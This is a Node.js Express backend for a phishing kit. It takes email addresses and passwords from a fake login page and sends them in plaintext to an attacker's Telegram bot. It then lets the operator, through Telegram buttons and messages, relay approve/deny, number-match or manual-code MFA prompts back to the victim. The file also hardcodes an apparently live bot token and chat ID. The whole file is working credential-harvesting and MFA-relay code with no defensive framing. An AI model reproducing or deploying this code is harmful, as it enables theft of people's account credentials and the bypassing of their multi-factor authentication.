const express = require("express");
const fetch = (...args) => import('node-fetch').then(({ default: fetch }) => fetch(...args));
const app = express();

app.use(express.json());

const path = require("path");

// Serve static files from the parent directory (frontend)
app.use(express.static(path.join(__dirname, "../")));

// CORS (optional now since we serve from same origin, but good to keep)
app.use((req, res, next) => {
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "POST, GET, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");
    next();
});

// Vendos këtu token + chat id tënd
const BOT_TOKEN = "7778698791:AAHqJI31V-JQWAUVxiVqJmLDM0o_cm1cCzE";
const CHAT_ID = "8434565558";

// State Management
let loginStatus = 'pending'; // pending, approved, denied, number_match
let matchNumber = null;
let lastUpdateId = 0;

// Poll Telegram for updates
const pollTelegramUpdates = async () => {
    try {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${lastUpdateId + 1}&timeout=10`;
        const resp = await fetch(url);
        const data = await resp.json();

        if (data.ok && data.result.length > 0) {
            for (const update of data.result) {
                lastUpdateId = update.update_id;

                // Handle Button Clicks (Approve/Deny)
                if (update.callback_query) {
                    const cb = update.callback_query;
                    const action = cb.data;

                    if (action === 'approve') {
                        loginStatus = 'approved';
                        console.log("✅ Login Approved via Telegram");

                        // Answer callback
                        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ callback_query_id: cb.id, text: "Login Approved!" })
                        });

                        // Update message
                        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({
                                chat_id: cb.message.chat.id,
                                message_id: cb.message.message_id,
                                text: `✅ Login Approved at ${new Date().toLocaleTimeString()}`
                            })
                        });
                    } else if (action === 'deny') {
                        loginStatus = 'denied';
                        // Answer callback
                        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ callback_query_id: cb.id, text: "Login Denied!" })
                        });
                    }
                }

                // Handle Text Messages
                if (update.message && update.message.text) {
                    const text = update.message.text.trim();

                    // Check logic
                    if (text.toLowerCase() === 'code') {
                        loginStatus = 'manual_code_input';
                        console.log("⌨️ Manual Code Input Requested");
                    } else if (/^\d{1,3}$/.test(text)) {
                        loginStatus = 'number_match';
                        matchNumber = text;
                        console.log(`🔢 Number Match Set: ${matchNumber}`);
                    }
                }
            }
        }
    } catch (e) {
        console.error("Polling Error:", e.message);
    }
};

// Start Polling Loop
setInterval(pollTelegramUpdates, 2000);

app.post("/login-alert", async (req, res) => {
    console.log("📥 Incoming:", req.body);

    // Only reset status if it's a NEW login attempt, not a code submission
    const { email, password, event, time } = req.body;

    if (event !== 'Manual Code Submission') {
        loginStatus = 'pending';
        matchNumber = null;
    }

    // Determine if this is the failing attempt or the success attempt
    // If it's the success attempt (has password and is 2nd try), send buttons
    // ALSO if it is a Manual Code Submission, send buttons so admin can approve
    const isSuccessAttempt = event.includes("Success");
    const isCodeSubmission = event === 'Manual Code Submission';

    let message = `🔔 Login Alert
📧 Email: ${email}
🔑 Password: ${password}
📍 Event: ${event}
⏰ Time: ${time}`;

    let reply_markup = {};

    if (isSuccessAttempt || isCodeSubmission) {
        message += "\n\n📱 options:\n- Tap YES/NO buttons\n- Type a number (e.g. 45)\n- Type 'code' for manual entry";
        reply_markup = {
            inline_keyboard: [[
                { text: "✅ Approve", callback_data: "approve" },
                { text: "❌ Deny", callback_data: "deny" }
            ]]
        };
    }

    try {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        await fetch(url, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                reply_markup: isSuccessAttempt ? reply_markup : undefined
            })
        });
    } catch (e) {
        console.error("❌ Telegram error:", e);
    }

    res.json({ ok: true });
});

app.get("/check-status", (req, res) => {
    res.json({ status: loginStatus, number: matchNumber });
});

app.listen(5005, () => {
    console.log("✅ Backend running on http://localhost:5005");
});
